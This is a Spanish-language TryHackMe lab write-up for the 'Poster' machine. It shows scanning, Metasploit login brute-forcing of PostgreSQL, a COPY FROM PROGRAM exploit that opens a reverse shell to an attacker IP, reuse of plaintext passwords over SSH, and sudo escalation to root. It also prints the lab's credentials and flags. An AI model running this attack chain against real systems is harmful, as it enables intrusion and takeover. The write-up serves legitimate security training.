---
layout: writeup
title: Poster - TryHackMe
excerpt: "Para resolver Poster se realizó un reconocimiento inicial identificando servicios SSH, HTTP y PostgreSQL. Durante la enumeración se obtuvieron credenciales válidas del servicio PostgreSQL mediante el uso de Metasploit. A partir de estas, se logró acceso inicial al sistema mediante la explotación del servicio de base de datos. Finalmente, se realizó movimiento lateral entre usuarios y se escalaron privilegios hasta obtener acceso como root."
date: 2026-04-12
classes: wide
header:
  teaser: /assets/images/thm-writeup-poster/poster_logo.png
  teaser_home_page: true
  icon: /assets/images/tryhackme.png
categories:
  - TryHackMe
tags:
  - Linux
  - PostgreSQL
  - Metasploit
  - SSH
  - Credential Reuse
  - Lateral Movement
---

![Logo Máquina Poster](/assets/images/thm-writeup-poster/poster_logo.png)

Para resolver Poster se realizó un reconocimiento inicial identificando servicios SSH, HTTP y PostgreSQL. Durante la enumeración se obtuvieron credenciales válidas del servicio PostgreSQL mediante el uso de ***Metasploit***. A partir de estas, se logró acceso inicial al sistema mediante la explotación del servicio de base de datos. Finalmente, se realizó movimiento lateral entre usuarios y se escalaron privilegios hasta obtener acceso como `root`.

## Reconocimiento

Primero, realizamos un escaneo con Nmap para descubrir los puertos y servicios que están expuestos en la máquina.

```bash
nmap -p- --open -sVC --min-rate 5000 -n -Pn <IP victima>
```

![Escaneo puertos Nmap](/assets/images/thm-writeup-poster/scanPorts.png)

Como podemos ver, nos ha reportado varios puertos abiertos: el puerto 22 ***SSH***, el puerto 80 servidor ***Apache*** y el puerto 5432 de ***PostgreSQL*** (sistema de gestión de bases de datos relacional que permite almacenar y gestionar información).

## Enumeración

Una vez hemos comprobado qué puertos están abiertos y que se está ejecutando en ellos, vamos a indagar más.

Primero, el puerto 22 SSH es un protocolo que nos permite entablar una conexión remota con la máquina víctima proporcionándonos una shell, pero no podemos acceder ya que necesitamos credenciales válidas.

Después, está el puerto 80 servidor Apache al que accederemos mediante el navegador. Nos muestra una página donde podemos registrarnos con un correo electrónico, pero no se observan peticiones dinámicas ni interacción con el backend.

```
http://<IP victima>/
```

![Acceso servidor Apache](/assets/images/thm-writeup-poster/accesoServerApache.png)

Para analizar más en detalle, vamos a hacer descubrimientos de directorios en el servidor. Para ello, utilizaremos la herramienta Gobuster que nos reportará que directorios válidos podemos acceder.

```bash
gobuster dir -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://<IP victima>/ -t 100 -r
```

![Enumerar Gobuster servidor Apache](/assets/images/thm-writeup-poster/gobusterServerApache.png)

Nos ha reportado dos directorio accesibles: `/images` y `/assets`.

Analizando el sitio web, podemos deducir que no contiene información relevante, ya que todo su contenido es estático y no hace peticiones.

Luego, el puerto 5432 de PostgreSQL nos permite acceder a una base de datos. Si tenemos credenciales válidas, podremos enumerar tanto las bases de datos como la información almacenada en ella. Para ello, vamos a utilizar la herramienta ***Metasploit*** para facilitarnos dicha enumeración.

Primero, ejecutamos la herramienta ***Metasploit***.

```bash
msfconsole
```

![Ejecutar Metasploit](/assets/images/thm-writeup-poster/ejecutarMetasploit.png)

Luego, vamos a buscar módulos que nos permitan obtener más información.

```bash
search type:auxiliary postgre
```

![Search PostgreSQL](/assets/images/thm-writeup-poster/searchPostgreSQL.png)

Nos ha reportado varios módulos que podemos utilizar. Los más destacables se irán utilizando para analizar qué información nos proporcionan.

Empezamos por el módulo `auxiliary/scanner/postgres/postgres_login`, nos permite obtener credenciales válidas para acceder a la base de datos. Para utilizar dicho módulo, configuramos dichas opciones necesarias.

```bash
use auxiliary/scanner/postgres/postgres_login

set RHOSTS <IP victima>

run
```

![Módulo Login](/assets/images/thm-writeup-poster/moduloLogin.png)

Nos ha reportado unas credenciales válidas: `postgres:password`. Ahora que tenemos credenciales válidas, vamos a utilizar el módulo `auxiliary/admin/postgres/postgres_sql`, nos permite ejecutar consultas SQL en la base de datos. Para utilizar dicho módulo, configuramos dichas opciones necesarias.

```bash
use auxiliary/admin/postgres/postgres_sql

set RHOSTS <IP victima>

set PASSWORD password

run
```

![Módulo SQL](/assets/images/thm-writeup-poster/moduloSQL.png)

Como podemos ver, se ha ejecutado correctamente dicha consulta `select version()` (consulta por defecto del módulo) y nos muestra que versión tiene ***PostgreSQL*** (`PostgreSQL 9.5.21`).

La herramienta ***Metasploit*** nos facilita mucho la fase de enumeración. En nuestro caso hemos obtenido mucha información del servicio ***PostgreSQL***, como credenciales válidas.

## Explotación

Teniendo todos los datos que hemos enumerado en la fase anterior, vamos a intentar acceder por el servicio PostgreSQL.

Continuamos utilizando Metasploit. Vamos a buscar módulos que nos permitan obtener una shell con dichas credenciales obtenidas: `postgres:password`.

```bash
search type:exploit postgre
```

![Search Exploit PostgreSQL](/assets/images/thm-writeup-poster/searchExploitPostgreSQL.png)

Investigando, vamos a utilizar el módulo `exploit/multi/postgres/postgres_copy_from_program_cmd_exec`, este permite obtener una shell de la máquina víctima mediante las credenciales obtenidas. Para utilizar dicho módulo, configuramos dichas opciones necesarias.

```bash
use exploit/multi/postgres/postgres_copy_from_program_cmd_exec

set RHOSTS <IP victima>

set LHOST <IP atacante>

set PASSWORD password

run
```

![Módulo Cmd Exec](/assets/images/thm-writeup-poster/moduloCmdExec.png)

Al ejecutar dicho módulo, nos ha entablado una shell correctamente en la máquina víctima con el usuario `postgres`.

## Post-explotación

Ahora que tenemos acceso al equipo víctima, solo debemos de elevar nuestros privilegios hacia el usuario `root`.

Analizando la máquina, podemos ver que tenemos acceso a un archivo del usuario `dark` llamado `credentials.txt`, ubicado en su directorio personal.

```bash
cat /home/dark/credentials.txt
```

![Archivo Credentials](/assets/images/thm-writeup-poster/archivoCredentials.png)

Este archivo contiene credenciales para acceder con el usuario `dark`. Para ello, vamos a acceder mediante el servicio SSH con dichas credenciales (`dark:qwerty1234#!hackme`).

```bash
ssh dark@<IP victima>
```

![Dark SSH](/assets/images/thm-writeup-poster/darkSSH.png)

Con dichas credenciales hemos accedido correctamente a la máquina víctima con el usuario `dark`.

Si analizamos la máquina en busca de más archivos, podemos encontrar un archivo llamado `config.php` ubicado en los directorios del sitio web. Contiene unas posibles credenciales del usuario `alison` para la base de datos, pero puede ser que haya reutilización de contraseñas.

```bash
cat /var/www/html/config.php
```

![Archivo Config](/assets/images/thm-writeup-poster/archivoConfig.png)

Para ello, vamos a comprobar si podemos acceder a través del servicio SSH con las nuevas credenciales (`alison:p4ssw0rdS3cur3!#`). Como podemos ver, hemos accedido correctamente al usuario `alison`.

```bash
ssh alison@<IP victima>
```

![Alison SSH](/assets/images/thm-writeup-poster/alisonSSH.png)

Podemos obtener la flag del usuario (`THM{postgresql_fa1l_conf1gurat1on}`) del archivo `user.txt`, en el directorio personal.

```bash
cat user.txt
```

![Flag User](/assets/images/thm-writeup-poster/flagUser.png)

Con este usuario tenemos acceso total a la máquina, ya que tenemos permisos de `sudo` completos y tenemos la contraseña que hemos obtenido anteriormente.

```bash
sudo -l
```

![Sudo Permisos Usuario](/assets/images/thm-writeup-poster/sudoPermisos.png)

Podemos acceder al usuario `root` mediante el permiso `sudo`.

```bash
sudo su
```

![Sudo Root](/assets/images/thm-writeup-poster/sudoRoot.png)

Por último, podemos obtener la flag de root (`THM{c0ngrats_for_read_the_f1le_w1th_credent1als}`) del archivo `root.txt` en su directorio personal.

```bash
cat /root/root.txt
```

![Flag Root](/assets/images/thm-writeup-poster/flagRoot.png)

## Conclusión

En esta máquina se identificaron varios servicios expuestos, destacando SSH, un servidor web y una base de datos PostgreSQL. Durante la enumeración se logró obtener credenciales válidas del servicio PostgreSQL mediante el uso de herramientas automatizadas.

A partir de estas credenciales, se consiguió acceso inicial a la máquina mediante la explotación del servicio de base de datos. Una vez dentro, se realizó enumeración interna que permitió obtener nuevas credenciales, facilitando el movimiento lateral entre usuarios.

Finalmente, se identificaron permisos elevados mediante el uso de `sudo`, lo que permitió escalar privilegios hasta `root` y comprometer completamente la máquina.